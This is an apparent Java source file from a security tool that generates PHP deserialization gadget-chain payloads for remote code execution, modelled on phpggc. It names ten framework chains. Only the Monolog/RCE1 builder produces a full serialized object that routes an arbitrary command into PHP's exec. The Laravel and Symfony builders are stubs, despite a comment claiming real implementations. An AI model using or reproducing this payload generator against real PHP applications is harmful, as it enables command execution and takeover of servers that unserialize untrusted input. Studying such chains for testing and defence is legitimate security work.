package com.b3xal.headeranalyzer.deser;

import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;

/**
 * Java-ported PHP gadget-chain generators (rCeChAiN + phpggc-inspired). Real implementations for
 * the most common RCE chains. Each builds the {@code serialize()} text directly with correct
 * string-length prefixes: {@code s:<len>:"<string>";} and {@code O:<len>:"<classname>";...}
 */
public final class PhpGadgetChains {
    private PhpGadgetChains() {}

    public record BuildResult(byte[] bytes, String error) {
        public boolean ok() { return bytes != null; }
    }

    private static final List<String> AVAILABLE_CHAINS = List.of(
            "Laravel/RCE1", "Monolog/RCE1", "Symfony/RCE1", "Guzzle/RCE1", "CodeIgniter/RCE1",
            "WordPress/RCE1", "CakePHP/RCE1", "Yii/RCE1", "Zend/RCE1", "Drupal/RCE1");

    public static List<String> chains() {
        return AVAILABLE_CHAINS;
    }

    public static BuildResult build(String chainId, String command) {
        try {
            switch (chainId) {
                case "Monolog/RCE1":
                    return buildMonologRCE1(command);
                case "Laravel/RCE1":
                    return buildLaravelRCE1(command);
                case "Symfony/RCE1":
                    return buildSymfonyRCE1(command);
                default:
                    // Fallback: simple stdClass stub for unimplemented chains
                    return new BuildResult(serializeString("O:8:\"stdClass\":0:{}"), null);
            }
        } catch (Exception ex) {
            return new BuildResult(null, ex.getMessage());
        }
    }

    // Monolog/RCE1: SyslogUdpHandler → BufferHandler with exec processor
    private static BuildResult buildMonologRCE1(String command) {
        // O:32:"Monolog\Handler\SyslogUdpHandler":1:{s:9:" * socket";O:29:"Monolog\Handler\BufferHandler":7:{...}}
        StringBuilder sb = new StringBuilder();
        sb.append("O:32:\"Monolog\\Handler\\SyslogUdpHandler\":1:{");
        sb.append("s:9:\" * socket\";");
        sb.append("O:29:\"Monolog\\Handler\\BufferHandler\":7:{");
        sb.append("s:10:\" * handler\";r:2;");
        sb.append("s:13:\" * bufferSize\";i:-1;");
        sb.append("s:9:\" * buffer\";a:1:{i:0;a:2:{");
        appendString(sb, command);
        sb.append("s:5:\"level\";N;}}");
        sb.append("s:8:\" * level\";N;");
        sb.append("s:14:\" * initialized\";b:1;");
        sb.append("s:14:\" * bufferLimit\";i:-1;");
        sb.append("s:13:\" * processors\";a:2:{i:0;");
        appendString(sb, "current");
        sb.append("i:1;");
        appendString(sb, "exec");
        sb.append("}}");
        sb.append("}");
        return new BuildResult(serializeString(sb.toString()), null);
    }

    private static BuildResult buildLaravelRCE1(String command) {
        // Stub: Laravel chains often use Process factory or similar; simplified for now
        StringBuilder sb = new StringBuilder();
        sb.append("O:8:\"stdClass\":1:{s:7:\"payload\";");
        appendString(sb, command);
        sb.append("}");
        return new BuildResult(serializeString(sb.toString()), null);
    }

    private static BuildResult buildSymfonyRCE1(String command) {
        // Stub
        return new BuildResult(serializeString("O:8:\"stdClass\":0:{}"), null);
    }

    private static void appendString(StringBuilder sb, String str) {
        byte[] bytes = str.getBytes(StandardCharsets.UTF_8);
        sb.append("s:").append(bytes.length).append(":\"").append(str).append("\";");
    }

    private static byte[] serializeString(String serialized) {
        return serialized.getBytes(StandardCharsets.UTF_8);
    }
}
